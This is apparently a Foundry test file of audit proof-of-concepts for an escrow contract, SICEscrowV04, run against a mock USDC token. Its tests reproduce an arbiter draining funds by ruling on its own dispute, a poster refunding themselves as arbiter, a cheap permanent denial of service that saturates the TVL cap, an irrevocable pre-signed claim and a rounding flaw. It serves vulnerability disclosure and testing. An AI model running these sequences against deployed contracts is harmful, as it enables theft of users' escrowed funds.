// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";
import {MockUSDC} from "../src/MockUSDC.sol";
import {SICEscrowV04} from "../contracts/SICEscrowV04.sol";

/// @title SICEscrowV04PostPatchAuditTest
/// @notice Reproducible PoCs for post-da91dbf findings on SICEscrowV04 (Base Sepolia chainId 84532).
contract SICEscrowV04PostPatchAuditTest is Test {
    uint64 internal constant REVIEW_WINDOW = 1 hours;
    uint256 internal constant WORKER_KEY = 0xA11CE;

    MockUSDC internal usdc;
    SICEscrowV04 internal escrow;

    address internal feeRecipient;
    address internal arbiter;
    address internal poster;
    address internal worker;
    address internal attacker;
    address internal attacker2;
    address internal relayer;

    bytes32 internal constant SPEC = keccak256("spec-1");
    bytes32 internal constant RESULT = keccak256("result-1");
    bytes32 internal constant REASON = keccak256("dispute-reason-1");

    function setUp() public {
        vm.chainId(84532); // Base Sepolia
        usdc = new MockUSDC();
        feeRecipient = makeAddr("feeRecipient");
        arbiter = makeAddr("arbiter");
        poster = makeAddr("poster");
        worker = vm.addr(WORKER_KEY);
        attacker = makeAddr("attacker");
        attacker2 = makeAddr("attacker2");
        relayer = makeAddr("relayer");

        escrow = new SICEscrowV04(address(usdc), feeRecipient, arbiter, 50, REVIEW_WINDOW, false);

        usdc.mint(poster, 5_000e6);
        usdc.mint(attacker, 5_000e6);
        vm.prank(poster);
        usdc.approve(address(escrow), type(uint256).max);
        vm.prank(attacker);
        usdc.approve(address(escrow), type(uint256).max);
    }

    /// @notice [HIGH-1A] Arbiter can claim any open task, submit junk, dispute, self-rule 100%, and drain in 0s.
    function test_High1A_ArbiterAsWorkerAtomicSelfAdjudicationDrain() public {
        uint256 posterBefore = usdc.balanceOf(poster);
        uint256 arbiterBefore = usdc.balanceOf(arbiter);

        vm.prank(poster);
        uint256 taskId = escrow.postTask(100e6, uint64(block.timestamp + 1 days), SPEC, address(0));

        uint256 t0 = block.timestamp;
        vm.startPrank(arbiter);
        escrow.claimTask(taskId);
        escrow.submitResult(taskId, keccak256("junk"));
        escrow.disputeTask(taskId, REASON);
        escrow.resolveDispute(taskId, 10_000);
        escrow.claim(arbiter, 99.5e6);
        vm.stopPrank();

        assertEq(block.timestamp - t0, 0, "reviewWindow completely bypassed");
        assertEq(posterBefore - usdc.balanceOf(poster), 100e6);
        assertEq(usdc.balanceOf(arbiter) - arbiterBefore, 99.5e6);
        assertEq(escrow.claimable(feeRecipient), 0.5e6);
        assertEq(uint8(escrow.getTask(taskId).status), uint8(SICEscrowV04.Status.Accepted));
    }

    /// @notice [HIGH-1B] Poster can set taskArbiter_ = msg.sender and rule 0 bps after worker submits work.
    function test_High1B_PosterAsTaskArbiterSelfRefund() public {
        vm.prank(poster);
        uint256 taskId = escrow.postTask(50e6, uint64(block.timestamp + 1 days), SPEC, poster);

        vm.startPrank(worker);
        escrow.claimTask(taskId);
        escrow.submitResult(taskId, RESULT);
        vm.stopPrank();

        vm.startPrank(poster);
        escrow.disputeTask(taskId, REASON);
        escrow.resolveDispute(taskId, 0);
        vm.stopPrank();

        assertEq(escrow.claimable(poster), 50e6);
        assertEq(escrow.claimable(worker), 0);
        assertEq(escrow.claimable(feeRecipient), 0);
    }

    /// @notice [HIGH-2] Leaving pull-credits unclaimed permanently saturates ABSOLUTE_MAX_TVL (1,000 USDC) for ~$5.025 fee.
    function test_High2_PermanentProtocolWideTvlCapDoSViaUnclaimedCredits() public {
        uint256 attStart = usdc.balanceOf(attacker) + usdc.balanceOf(attacker2);

        for (uint256 i = 0; i < 10; i++) {
            vm.prank(attacker);
            uint256 tid = escrow.postAndAssign(100e6, uint64(block.timestamp + 2 hours), SPEC, attacker2, address(0));
            vm.prank(attacker2);
            escrow.submitResult(tid, RESULT);
            vm.prank(attacker);
            escrow.acceptTask(tid);
        }

        // Even after feeRecipient claims all $5 in fees, attacker tops up $5 more to hit 1,000 USDC strictly in attacker2.
        vm.prank(feeRecipient);
        escrow.claim(feeRecipient, 5e6);

        vm.prank(attacker);
        uint256 tid11 = escrow.postAndAssign(5e6, uint64(block.timestamp + 2 hours), SPEC, attacker2, address(0));
        vm.prank(attacker2);
        escrow.submitResult(tid11, RESULT);
        vm.prank(attacker);
        escrow.acceptTask(tid11);

        assertEq(escrow.totalEscrowed(), 0);
        assertEq(escrow.claimableTotal(), 1_000e6);

        // Honest users are completely bricked from opening even a 1 USDC task.
        vm.prank(poster);
        vm.expectRevert(abi.encodeWithSelector(SICEscrowV04.AmountExceedsTvlCap.selector, 1_001e6, 1_000e6));
        escrow.postTask(1e6, uint64(block.timestamp + 2 hours), SPEC, address(0));

        // Owner cannot raise maxTotalEscrowed above ABSOLUTE_MAX_TVL.
        vm.expectRevert(abi.encodeWithSelector(SICEscrowV04.TvlCapOutOfRange.selector, 1_001e6, 1_000e6));
        escrow.setMaxTotalEscrowed(1_001e6);

        // Attacker retains 100% liquidity on principal; net burned cost is only the 0.5% fee ($5.025).
        uint256 att2Credits = escrow.claimable(attacker2);
        vm.prank(attacker2);
        escrow.claim(attacker2, att2Credits);
        uint256 attEnd = usdc.balanceOf(attacker) + usdc.balanceOf(attacker2);
        assertEq(attStart - attEnd, 5_025_000);
    }

    /// @notice [MEDIUM-3] Pre-signed claimFor authorization cannot be revoked when claimable[creditor] == 0.
    function test_Medium3_UnrevocablePreSignedClaimForWhenClaimableZero() public {
        assertEq(escrow.claimable(worker), 0);
        uint64 expiry = uint64(block.timestamp + 1 days);
        bytes32 digest = escrow.claimDigest(worker, relayer, 50e6, expiry);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(WORKER_KEY, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Worker attempts to bump claimNonce via claim() while balance is 0 -> reverts & rolls back nonce increment.
        uint256 nonceBefore = escrow.claimNonce(worker);
        vm.prank(worker);
        vm.expectRevert(SICEscrowV04.ClaimAmount.selector);
        escrow.claim(worker, 0);
        assertEq(escrow.claimNonce(worker), nonceBefore);

        // Task settles later; relayer executes the stale pre-signed authorization.
        vm.prank(poster);
        uint256 tid = escrow.postAndAssign(60e6, uint64(block.timestamp + 2 hours), SPEC, worker, address(0));
        vm.prank(worker);
        escrow.submitResult(tid, RESULT);
        vm.prank(poster);
        escrow.acceptTask(tid);

        vm.prank(relayer);
        escrow.claimFor(worker, relayer, 50e6, expiry, sig);
        assertEq(usdc.balanceOf(relayer), 50e6);
    }

    /// @notice [LOW-4] Small-amount dispute with workerShareBps > 0 truncates workerGross to 0 and records Status.Refunded.
    function test_Low4_SmallAmountDisputeStatusTruncation() public {
        vm.prank(poster);
        uint256 tid = escrow.postTask(100, uint64(block.timestamp + 2 hours), SPEC, address(0));
        vm.startPrank(worker);
        escrow.claimTask(tid);
        escrow.submitResult(tid, RESULT);
        vm.stopPrank();

        vm.prank(poster);
        escrow.disputeTask(tid, REASON);
        vm.prank(arbiter);
        escrow.resolveDispute(tid, 50); // 0.5% of 100 micro-USDC -> workerGross == 0

        SICEscrowV04.Task memory t = escrow.getTask(tid);
        assertEq(t.workerGross, 0);
        assertEq(uint8(t.status), uint8(SICEscrowV04.Status.Refunded));
    }
}
